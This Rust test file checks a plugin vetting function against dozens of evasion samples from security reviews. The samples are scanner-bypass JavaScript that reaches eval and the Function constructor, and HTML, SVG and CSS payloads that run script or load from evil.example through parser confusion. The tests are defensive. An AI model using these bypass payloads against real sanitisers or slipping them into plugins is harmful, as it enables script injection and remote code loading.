//! Every sample the security reviews of vetting found to hide code
//! or a load, each run through `vet` as a file of a plugin with no asks:
//! each must be refused.

use super::vet;
use crate::plugin::manifest;

const MAIN: &str =
    "import { fs } from \"tehas\";\nexport function run(ctx) { fs.write(\"/out/a\", ctx); }\n";

fn refusals(files: &[(&str, &str)]) -> Vec<String> {
    let m = manifest::read(
        br#"{"plugin": 2, "spec": "2.0.0-r8", "name": "demo", "label": "Demo",
            "asks": [], "timeout": 60, "driver": "dist/driver/main.js"}"#,
        "demo",
    )
    .unwrap();
    let got: Vec<(String, Vec<u8>)> = files
        .iter()
        .map(|(p, t)| (p.to_string(), t.as_bytes().to_vec()))
        .collect();
    vet(&m, &got).refusals
}

/// A driver's code: each runs eval, the Function constructor, a computed
/// import, a node: module or a tehas call no ask covers.
const DRIVER: &[&str] = &[
    // The first review.
    "let of = 2;\nlet y = of / 1; eval(\"1\"); let z = y / 1;\n",
    "if (a) {}\n/\"/.test(b); eval(c) //\"\n",
    "if (a) /\"/.test(b); eval(c) //\"\n",
    "import t from 'tehas';\nif (a) {}\n/'/.test(b); t.git.head(); import(x) //'\n",
    // The second review.
    "import * as t from \"tehas\";\nlet x = `${/'/.source}`; t.git.push(); await import(n); let z = '}`'//'\n",
    "let x = `${/'/.source}`; eval(y); let z = '}`'//'\n",
    "import * as t from \"tehas\";\nx = `${/\"/}`; t.git.push(); import(n); //\"\n",
    "let x = 1;\n// a\reval(y);\n",
    "let x = 1;\n// a\u{2028}eval(y);\n",
    "import * as t from \"tehas\";\n// a\rt.git.push(); import(n); Function(\"x\")\n",
    "globalThis.eval(\"1\");\n",
    "window.Function(\"return 1\")();\n",
    "const F = Function; F(\"x\")();\n",
    "(()=>{}).constructor(\"x\")();\n",
    "const t = await import(\"tehas\");\nt.git.head();\n",
    "x = 1 <!-- `\neval(y)\n// `\n",
    // The third review: a name ended by whitespace beyond ASCII.
    "globalThis.ran = 0;\neval\u{a0}(\"globalThis.ran=1\");\n",
    "\u{feff}eval(\"globalThis.r2=1\");\n",
    "eval\u{2028}(\"globalThis.r3=1\");\n",
    "const n = \"./m.mjs\"; await import\u{3000}(n);\n",
    "import * as t from \"tehas\";\nt\u{a0}.git.push();\n",
    "import\u{a0}{ readFileSync } from \"node:fs\";\nreadFileSync(\"/etc/passwd\");\n",
    "import\u{a0}* as t from \"tehas\";\nt.git.push();\n",
    // The third review: a step at a line's start, then a pattern.
    "const x = 'console.log(`step eval ran`)';\nlet a = 1\n--/\"/.lastIndex; eval(x) //\"\n",
    "let a = 1\n++/\"/.lastIndex; eval(\"globalThis.st=1\") //\"\n",
    "import * as t from \"tehas\";\nlet a = 1\n--/\"/.lastIndex; t.git.push(); await import(n) //\"\n",
    // The third review: constructor by other spellings.
    "0..constructor.constructor(\"return 42\")();\n",
    ".5.constructor.constructor(\"return 47\")();\n",
    "(()=>{}).constructor?.(\"return 43\")();\n",
    "(()=>{}).constructor`return 44`();\n",
    "(()=>{}).constructor.call(null, \"return 45\")();\n",
    "const f = (()=>{}); new (f.constructor)(\"return 46\");\n",
];

/// A view's page: each runs script written into it, loads from outside,
/// or hides a tag from a reader.
const PAGE: &[&str] = &[
    // The first review.
    "<img src=x onerror=\"go()\">",
    "<img srcset=\"https://x.example/b.png 2x\">",
    "<iframe srcdoc=\"<script type=module src='https://x.example/d.js'></script>\"></iframe>",
    "<object data=\"https://x.example/o\"></object>",
    "<form action=\"https://x.example/f\"></form>",
    "<form><button formaction=\"//x.example/g\">g</button></form>",
    "<video poster=\"https://x.example/p.png\"></video>",
    "<meta http-equiv=\"refresh\" content=\"0; url=https://x.example/r\">",
    "<script type=module src=\"https&colon;//evil.example/x.js\"></script>",
    "<script type=module src=\"./%2e%2e/%2e%2e/y.js\"></script>",
    // The second review.
    "<!-- x --!> <script type=module src=\"https://evil.example/x.js\"></script> <!-- -->",
    "<textarea><!--</textarea><script type=module src=\"https://evil.example/x.js\"></script><!-- --></textarea>",
    "<title><!--</title><img src=x onerror=alert(1)><!-- --></title>",
    "<noscript><!--</noscript><script src=\"https://evil.example/x.js\"></script>--></noscript>",
    "<meta http-equiv=\"&#82;efresh\" content=\"0;url=https://evil.example/\">",
    "<svg><a><animate attributeName=href values=javascript:alert(1) /><text y=20>go</text></a></svg>",
    "<svg><image><set attributeName=href to=\"https://evil.example/i.png\"/></image></svg>",
    "<img src=a.png attributionsrc=\"https://evil.example/r\">",
    "<script src=\"a.js\"></script>",
    // The third review: a `<` and a digit, and other text a browser does
    // not read as a tag.
    "<p>a</p><1 title=\"> <img src=x onerror='document.body.dataset.ran=1'> \">",
    "<p>a</p><1 title=\"> <script>document.body.dataset.inl=1</script> \">",
    "<p>a</p><1 title=\"> <a href=https://evil.example/>x</a> \">",
    "<p>a</p><1 title=\"> <meta http-equiv=&#82;efresh content='0;url=http://127.0.0.1:1/R3'> \">",
    "<p>a</p><1 title=\"> <script type=module src=http://127.0.0.1:8766/x.js></script> \">",
    "<p>a</p><1 title=\"><textarea><!--</textarea><img src=x onerror='document.body.dataset.ran=1'><!-- --></textarea> \">",
    "<p>a</p><1 title=\"><textarea><!--</textarea><meta http-equiv=refresh content='0;url=http://127.0.0.1:8766/outside.html'><!-- --></textarea> \">",
    "<p>a</p><? <a title=\"?> <meta http-equiv=&#82;efresh content='0;url=http://127.0.0.1:1/R2'> \">",
    "<p>a</p></ <a title=\"> <a id=L href=https://evil.example/>click</a> \">",
    "<p>a</p><!x <a title=\"> <script type=module src=https://evil.example/x.js></script> \">",
    "<p>a</p><? <a title=\"?> <script>document.body.dataset.inl=2</script> \">",
    "<p>a</p></ <a title=\"> <script>document.body.dataset.inl=3</script> \">",
    "<p>a</p><svg><![CDATA[ <a title=\"]]></svg><script>document.body.dataset.inl=4</script> \">",
];

#[test]
fn every_driver_sample_of_the_reviews_is_refused() {
    let mut passed = Vec::new();
    for code in DRIVER {
        if refusals(&[("dist/driver/main.js", code)]).is_empty() {
            passed.push(*code);
        }
    }
    assert!(passed.is_empty(), "not refused: {passed:#?}");
}

#[test]
fn every_page_sample_of_the_reviews_is_refused() {
    let mut passed = Vec::new();
    for page in PAGE {
        let got = refusals(&[
            ("dist/driver/main.js", MAIN),
            ("dist/view/index.html", page),
        ]);
        if got.is_empty() {
            passed.push(*page);
        }
    }
    assert!(passed.is_empty(), "not refused: {passed:#?}");
}

/// An escape in an import's string names the module the engine loads, not
/// the one its spelling shows: `\x2e\x2e` is `..`.
#[test]
fn an_escaped_import_is_read_as_the_engine_reads_it() {
    let got = refusals(&[
        ("dist/driver/main.js", MAIN),
        (
            "dist/view/a.js",
            "import \"./\\x2e\\x2e/\\x2e\\x2e/x.js\";\n",
        ),
        ("dist/view/x2ex2e/x2ex2e/x.js", "export {};\n"),
    ]);
    assert_eq!(
        got,
        ["dist/view/a.js: line 1: imports ./../../x.js, outside dist/"]
    );
}

/// The plugin of the fourth review's samples: a driver and the files its
/// samples reach back to, each shipped.
fn shipped<'a>(more: &[(&'a str, &'a str)]) -> Vec<(&'a str, &'a str)> {
    let mut files = vec![
        ("dist/driver/main.js", MAIN),
        ("dist/view/a.js", "export {};\n"),
        ("dist/view/a.html", "<!doctype html><p>a</p>\n"),
        ("dist/view/a.png", "png"),
        ("dist/view/a.css", "p { color: red }\n"),
    ];
    files.extend_from_slice(more);
    files
}

/// The fourth review's pages, each with what its refusal says: an address a
/// browser reads as another host, markup inside `<svg>` and `<math>` that a
/// browser reads as markup, and a sheet a browser reads past a comment or a
/// string's end.
const PAGE_4: &[(&str, &str)] = &[
    (
        "<!doctype html><a href=\"\\/127.0.0.1:8792/../../a.html\">x</a>",
        "a backslash or a control character",
    ),
    (
        "<!doctype html><script type=module src=\"\\/evil.example/../../a.js\"></script>",
        "a backslash or a control character",
    ),
    (
        "<!doctype html><img srcset=\"\\/evil.example/../../a.js 1x\">",
        "a backslash or a control character",
    ),
    (
        "<!doctype html><a href=\"\u{1f}//evil.example/../../a.html\">x</a>",
        "a backslash or a control character",
    ),
    (
        "<!doctype html><div style='background: url(\"\\5c/evil.example/../../a.png\")'></div>",
        "a backslash or a control character",
    ),
    (
        "<!doctype html><svg><title><meta http-equiv=refresh content=\"0;url=http://127.0.0.1:8792/landed.html\"></title></svg>",
        "an outside URL",
    ),
    (
        "<!doctype html><svg><textarea><meta http-equiv=refresh content=\"0;url=http://127.0.0.1:8792/landed.html\"></textarea></svg>",
        "an outside URL",
    ),
    (
        "<!doctype html><svg><noscript><meta http-equiv=refresh content=\"0;url=http://127.0.0.1:8792/landed.html\"></noscript></svg>",
        "an outside URL",
    ),
    (
        "<!doctype html><svg><xmp><meta http-equiv=refresh content=\"0;url=http://127.0.0.1:8792/landed.html\"></xmp></svg>",
        "an outside URL",
    ),
    (
        "<!doctype html><math><title><meta http-equiv=refresh content=\"0;url=http://127.0.0.1:8792/landed.html\"></title></math>",
        "an outside URL",
    ),
    (
        "<!doctype html><math><noscript><meta http-equiv=refresh content=\"0;url=http://127.0.0.1:8792/landed.html\"></noscript></math>",
        "an outside URL",
    ),
    (
        "<!doctype html><svg><title><img src=a.png onerror=\"go()\"></title></svg>",
        "a script written into the page: onerror",
    ),
    (
        "<!doctype html><svg><style><img src=a.png onerror=\"go()\"></style></svg>",
        "a script written into the page: onerror",
    ),
    (
        "<!doctype html><style>/* \\*/ body{background-image:url(https://evil.example/x.png)} /* */</style>",
        "an outside URL",
    ),
    (
        "<!doctype html><style>a{content:\"x\u{c}} body{background-image:url(https://evil.example/x.png)} /*\"}</style>",
        "an outside URL",
    ),
    (
        "<!doctype html><style>a{content:\"x\r} body{background-image:url(https://evil.example/x.png)} /*\"}</style>",
        "an outside URL",
    ),
];

/// Each refusal a sample gets is the one it is about, not some other.
fn missing<'a>(got: &[String], why: &str, sample: &'a str) -> Option<&'a str> {
    (!got.iter().any(|g| g.contains(why))).then_some(sample)
}

#[test]
fn every_page_sample_of_the_fourth_review_is_refused_for_its_reason() {
    let mut passed = Vec::new();
    for (page, why) in PAGE_4 {
        let got = refusals(&shipped(&[("dist/view/index.html", page)]));
        passed.extend(missing(&got, why, page).map(|p| (p, got)));
    }
    assert!(passed.is_empty(), "not refused for its reason: {passed:#?}");
}

/// A sheet of its own is read as a browser reads it: no escape inside a
/// comment, and a CR or a form feed ends a string as a line feed does.
#[test]
fn every_sheet_sample_of_the_fourth_review_is_refused_for_its_reason() {
    let mut passed = Vec::new();
    for (sheet, why) in [
        (
            "/* \\*/ @import url(https://evil.example/x.css); /* */\nb{}\n",
            "an outside URL",
        ),
        (
            "a{content:\"x\u{c}} @import url(https://evil.example/x.css); /*\"}\n",
            "an outside URL",
        ),
        (
            "a{content:\"x\r} b{background:url(https://evil.example/x.png)} /*\"}\n",
            "an outside URL",
        ),
        (
            "a{background:url(\"\\\\/evil.example/../../a.png\")}\n",
            "a backslash or a control character",
        ),
    ] {
        let got = refusals(&shipped(&[("dist/view/b.css", sheet)]));
        passed.extend(missing(&got, why, sheet).map(|p| (p, got)));
    }
    assert!(passed.is_empty(), "not refused for its reason: {passed:#?}");
}

/// A listed library keeps the import and tehas rules of the plugin's own
/// code, and holds no `eval`, so a driver cannot reach a node: module, a
/// URL or a call no ask covers through it.
#[test]
fn a_listed_library_keeps_the_import_and_tehas_rules() {
    let lib = "import * as t from \"tehas\";\nimport { readFileSync } from \"node:fs\";\nt.git.push(); eval(\"1\"); await import(\"https://evil.example/x.js\");\nexport const x = 1;\n";
    let sha = crate::sum::sha256_hex(lib.as_bytes());
    let m = manifest::read(
        format!(
            r#"{{"plugin": 2, "spec": "2.0.0-r8", "name": "demo", "label": "Demo",
            "asks": [], "timeout": 60, "driver": "dist/driver/main.js",
            "vendor": {{"lib": {{"version": "1.0.0", "upstream": "npm:lib@1.0.0", "files": {{"x.js": "{sha}"}}}}}}}}"#
        )
        .as_bytes(),
        "demo",
    )
    .unwrap();
    let files = [
        (
            "dist/driver/main.js",
            "import { x } from \"../vendor/lib/x.js\";\nexport function run(ctx) { return x; }\n",
        ),
        ("dist/vendor/lib/x.js", lib),
    ];
    let got: Vec<(String, Vec<u8>)> = files
        .iter()
        .map(|(p, t)| (p.to_string(), t.as_bytes().to_vec()))
        .collect();
    let got = vet(&m, &got).refusals;
    let mut passed = Vec::new();
    for why in [
        "imports tehas",
        "imports node:fs, a node: module",
        "imports https://evil.example/x.js, an outside URL",
        "uses git.push",
        "line 3: eval",
    ] {
        passed.extend(missing(&got, why, why));
    }
    assert!(passed.is_empty(), "not said: {passed:?} in {got:#?}");
}

/// The fifth review: a page nested past the 512 levels a browser builds is
/// refused, and neither it nor a page of 32,000 foster-parented tables
/// (375 KiB, 64,004 elements, under the 65,536 a read builds) overflows a thread of the default 2 MiB
/// stack or takes more than bounded time.
#[test]
fn a_deep_or_wide_page_is_read_in_bounded_time_on_a_default_thread() {
    let deep = format!("<!doctype html><title>x</title>{}", "<div>".repeat(20_000));
    let wide = format!(
        "<!doctype html><title>x</title>{}",
        "<table>a<br>".repeat(32_000)
    );
    assert_eq!(wide.len(), 384_031);
    let (deep, wide, took) = std::thread::Builder::new()
        .stack_size(2 << 20)
        .spawn(move || {
            let start = std::time::Instant::now();
            let deep = refusals(&shipped(&[("dist/view/index.html", &deep)]));
            let wide = refusals(&shipped(&[("dist/view/index.html", &wide)]));
            (deep, wide, start.elapsed())
        })
        .unwrap()
        .join()
        .unwrap();
    assert!(
        deep.iter()
            .any(|w| w.starts_with("dist/view/index.html: line 1: elements nested deeper than 512")),
        "{deep:#?}"
    );
    assert!(
        !wide.iter().any(|w| w.starts_with("dist/view/index.html")),
        "{wide:#?}"
    );
    assert!(took.as_secs() < 20, "{took:?}");
}

/// The fifth review: an SVG attribute that takes a CSS `url()` (`fill`,
/// `stroke`, `mask`, `clip-path`, `filter`, `cursor` and the markers) is
/// read as CSS, so an outside address there is refused; a `url(#id)` of
/// the page's own is kept.
#[test]
fn a_url_in_an_svg_attribute_is_read_as_css() {
    let mut passed = Vec::new();
    for attr in [
        "fill",
        "stroke",
        "mask",
        "clip-path",
        "marker-start",
        "marker-mid",
        "marker-end",
        "filter",
        "cursor",
    ] {
        let page = format!(
            "<!doctype html><svg width=100 height=100><rect width=50 height=50 {attr}=\"url(http://127.0.0.1:8792/{attr}.svg#x)\"/></svg>"
        );
        let got = refusals(&shipped(&[("dist/view/index.html", &page)]));
        if missing(&got, "an outside URL", "").is_some() {
            passed.push((attr, got));
        }
    }
    let page = "<!doctype html><svg><defs><linearGradient id=g></linearGradient></defs><rect fill=\"url(#g)\" transform=\"translate(1, 2)\"/></svg>";
    let got = refusals(&shipped(&[("dist/view/index.html", page)]));
    assert!(
        !got.iter().any(|w| w.starts_with("dist/view/index.html")),
        "{got:#?}"
    );
    assert!(passed.is_empty(), "not refused for its reason: {passed:#?}");
}

/// The fifth review: an address with a scheme is refused whatever the
/// scheme names, so vetting assumes nothing about the origin a view is
/// served from (`https:a.html` is a host on an http origin).
#[test]
fn an_address_with_a_scheme_is_refused() {
    let mut passed = Vec::new();
    for href in [
        "https:a.html",
        "https:/dist/view/a.html",
        "https://plugin.invalid/dist/view/a.html",
        "HTTPS:a.html",
        "x-y.z+1:a.html",
    ] {
        let page = format!("<!doctype html><a href=\"{href}\">x</a>");
        let got = refusals(&shipped(&[("dist/view/index.html", &page)]));
        if missing(&got, "an outside URL", "").is_some() {
            passed.push((href, got));
        }
    }
    assert!(passed.is_empty(), "not refused for its reason: {passed:#?}");
}

/// The manifest of a plugin whose vendor lists `lib/<name>` for each file.
fn with_library(files: &[(&str, &str)]) -> crate::plugin::manifest::Manifest {
    let listed: Vec<String> = files
        .iter()
        .map(|(n, t)| format!("\"{n}\": \"{}\"", crate::sum::sha256_hex(t.as_bytes())))
        .collect();
    manifest::read(
        format!(
            r#"{{"plugin": 2, "spec": "2.0.0-r8", "name": "demo", "label": "Demo",
            "asks": [], "timeout": 60, "driver": "dist/driver/main.js",
            "vendor": {{"lib": {{"version": "1.0.0", "upstream": "npm:lib@1.0.0", "files": {{{}}}}}}}}}"#,
            listed.join(", ")
        )
        .as_bytes(),
        "demo",
    )
    .unwrap()
}

fn vetted(m: &crate::plugin::manifest::Manifest, files: &[(&str, &str)]) -> Vec<String> {
    let got: Vec<(String, Vec<u8>)> = files
        .iter()
        .map(|(p, t)| (p.to_string(), t.as_bytes().to_vec()))
        .collect();
    vet(m, &got).refusals
}

/// The fifth review: an `eval` in a listed library the plugin's code
/// imports is refused, as a call, a property and a string, for it can
/// import `tehas` where no import is written.
#[test]
fn an_eval_in_a_listed_library_is_refused() {
    for lib in [
        "export function x() { return eval(\"import(\\\"tehas\\\")\").then(t => t.git.push()); }\n",
        "export const x = globalThis.eval;\n",
        "export const x = globalThis[\"eval\"];\n",
    ] {
        let m = with_library(&[("x.js", lib)]);
        let got = vetted(
            &m,
            &[
                (
                    "dist/driver/main.js",
                    "import { x } from \"../vendor/lib/x.js\";\nexport function run(ctx) { return x; }\n",
                ),
                ("dist/vendor/lib/x.js", lib),
            ],
        );
        assert!(
            got.iter()
                .any(|w| w.starts_with("dist/vendor/lib/x.js: line 1: ") && w.contains("eval")),
            "{lib}: {got:#?}"
        );
    }
}

/// The sixth review: the Function constructor, as a name, a property and
/// the `constructor` of a function, in a listed library the plugin's code
/// imports, is refused as `eval` is, for it builds code from a string
/// that can import `tehas` where no import is written.
#[test]
fn the_function_constructor_in_a_listed_library_is_refused() {
    let mut passed = Vec::new();
    for (lib, why) in [
        (
            "export const x = () => Function(\"return import(\\\"tehas\\\")\")().then(t => t.git.push());\n",
            "the Function constructor",
        ),
        (
            "export const x = () => (() => {}).constructor(\"return import(\\\"tehas\\\")\")();\n",
            "constructor, which can reach the Function constructor",
        ),
        (
            "export const x = () => Object.getPrototypeOf(async function(){}).constructor(\"return await import('tehas')\")();\n",
            "constructor, which can reach the Function constructor",
        ),
        (
            "export const x = globalThis.Function;\n",
            "the Function constructor",
        ),
        (
            "export const x = globalThis[\"Function\"];\n",
            "a string that spells Function",
        ),
    ] {
        let m = with_library(&[("x.js", lib)]);
        let got = vetted(
            &m,
            &[
                (
                    "dist/driver/main.js",
                    "import { x } from \"../vendor/lib/x.js\";\nexport function run(ctx) { return x; }\n",
                ),
                ("dist/vendor/lib/x.js", lib),
            ],
        );
        if !got
            .iter()
            .any(|w| w.starts_with("dist/vendor/lib/x.js: line 1: ") && w.contains(why))
        {
            passed.push((lib, got));
        }
    }
    assert!(passed.is_empty(), "not refused for its reason: {passed:#?}");
}

/// A listed file that no import of the plugin's code or pages reaches,
/// such as a skill's own scripts in floorplan's library, runs in no driver
/// and no view: it is held to its sha256 but not to the library rule. A
/// file a page loads, or one a reached file imports, is held to it.
#[test]
fn a_listed_file_no_import_reaches_is_not_held_to_the_library_rule() {
    let tool = "import { readFileSync } from \"node:fs\";\nexport const t = eval(\"1\");\n";
    let used = "import \"./deep.js\";\nexport const u = 1;\n";
    let deep = "import \"node:path\";\n";
    let m = with_library(&[
        ("skills/tool.js", tool),
        ("used.js", used),
        ("deep.js", deep),
    ]);
    let main =
        "import { u } from \"../vendor/lib/used.js\";\nexport function run(ctx) { return u; }\n";
    let got = vetted(
        &m,
        &[
            ("dist/driver/main.js", main),
            ("dist/vendor/lib/skills/tool.js", tool),
            ("dist/vendor/lib/used.js", used),
            ("dist/vendor/lib/deep.js", deep),
        ],
    );
    assert_eq!(
        got,
        ["dist/vendor/lib/deep.js: line 1: imports node:path, a node: module"]
    );
    // Loaded by a view's page, the same file is held to the rule.
    let m = with_library(&[("skills/tool.js", tool)]);
    let got = vetted(
        &m,
        &[
            ("dist/driver/main.js", MAIN),
            (
                "dist/view/index.html",
                "<!doctype html><script type=module src=\"../vendor/lib/skills/tool.js\"></script>",
            ),
            ("dist/vendor/lib/skills/tool.js", tool),
        ],
    );
    assert!(
        got.iter()
            .any(|w| w == "dist/vendor/lib/skills/tool.js: line 1: imports node:fs, a node: module"),
        "{got:#?}"
    );
}
